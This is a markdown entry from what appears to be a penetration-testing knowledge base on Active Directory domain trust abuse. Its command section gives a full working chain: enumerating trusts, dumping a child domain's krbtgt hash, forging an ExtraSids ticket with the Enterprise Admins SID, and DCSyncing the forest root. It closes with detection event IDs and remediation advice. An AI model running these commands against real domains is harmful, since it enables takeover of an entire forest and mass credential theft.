---
id: AD-TRUST-ABUSE
title: "Domain Trust Abuse (SID History / Cross-Forest Escalation)"
category: active-directory
attack: ["T1134.005", "T1558.001", "T1482"]
platforms: ["windows", "linux", "ad"]
tags: ["trust", "sid-history", "cross-forest", "extrasids", "enterprise-admins"]
tools: ["impacket", "mimikatz", "powerview", "netexec"]
risk: high
---
# Domain Trust Abuse (SID History / Cross-Forest Escalation)

> **ATT&CK:** T1134.005, T1558.001, T1482 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

Within a single forest, SID filtering is not applied to intra-forest (parent/child) trusts, so a SID from the forest root inserted into a ticket's PAC is honoured domain-wide. By forging a golden/inter-realm TGT in a compromised child domain and adding the root domain's Enterprise Admins SID (RID 519) via the ExtraSids / SID history field, an attacker escalates from any child domain to the entire forest. Cross-forest trusts normally enforce SID filtering, but trusts with filtering/quarantine disabled or TGT delegation enabled can be abused the same way.

## Commands

```bash
# Windows: enumerate all domain/forest trusts with direction and type.
nltest /domain_trusts /all_trusts
# Linux: enumerate trust relationships over LDAP (or PowerView Get-DomainTrust).
netexec ldap <DC_IP> -u <USER> -p '<PASSWORD>' -M enum_trusts
# Recover the child domain SID and the root domain SID (Enterprise Admins = <ROOT_DOMAIN_SID>-519).
lookupsid.py <CHILD_DOMAIN>/<USER>:'<PASSWORD>'@<CHILD_DC>
# Extract the child domain's krbtgt hash (requires child Domain Admin) to forge the inter-realm TGT.
secretsdump.py <CHILD_DOMAIN>/<ADMIN>:'<PASSWORD>'@<CHILD_DC> -just-dc-user <CHILD_DOMAIN>/krbtgt
# Forge a TGT in the child whose PAC carries the root's Enterprise Admins SID via SID history.
ticketer.py -nthash <CHILD_KRBTGT_HASH> -domain-sid <CHILD_DOMAIN_SID> -domain <CHILD_DOMAIN> -extra-sid <ROOT_DOMAIN_SID>-519 <USER>
# Impacket's end-to-end child-to-parent escalation: dumps child krbtgt, forges the ExtraSids ticket, and targets the root DC automatically.
raiseChild.py <CHILD_DOMAIN>/<CHILD_ADMIN>:'<PASSWORD>'
# Use the forged ticket to DCSync the forest root domain.
export KRB5CCNAME=<USER>.ccache ; secretsdump.py -k -no-pass <ROOT_DOMAIN>/<USER>@<ROOT_DC_FQDN> -just-dc
```

## Detection & OPSEC

the forgery is offline, but its prerequisites and use are visible. Dumping the child krbtgt via DCSync shows 4662 with the DS-Replication-Get-Changes GUIDs from a non-DC host; using the ExtraSids ticket against the root DC generates cross-domain 4769 (TGS-REQ) and, for the final DCSync, further 4662 replication events. The forged PAC carries a SID history (Enterprise Admins RID 519) that does not legitimately belong to the principal - detectable through PAC/group-membership inspection (4627) and events 4765/4766 (SID History added/failed to add). Long ticket lifetimes and RC4 are the usual golden-ticket tells. raiseChild chains all of this and is loud.

## Remediation

Treat the forest, not the domain, as the security boundary: child-to-parent SID-history abuse works because SID filtering is not applied within a forest, so compromise of any child domain compromises the root - protect every domain's krbtgt and Tier-0 assets equally. For external trusts keep SID filtering / quarantine enabled (netdom trust /quarantine:yes) and for forest trusts leave the default SID filtering in place (do not disable it); avoid cross-trust TGT delegation (netdom trust /EnableTGTDelegation:No) and use selective authentication where possible. If a golden/forged ticket is suspected, rotate krbtgt twice. Monitor for 4662 replication from non-DCs (DCSync), unexpected cross-domain TGS requests, and SID history on accounts that were never migrated.

## References

- https://attack.mitre.org/techniques/T1134/005/
- https://www.thehacker.recipes/ad/movement/trusts
- https://adsecurity.org/?p=1640

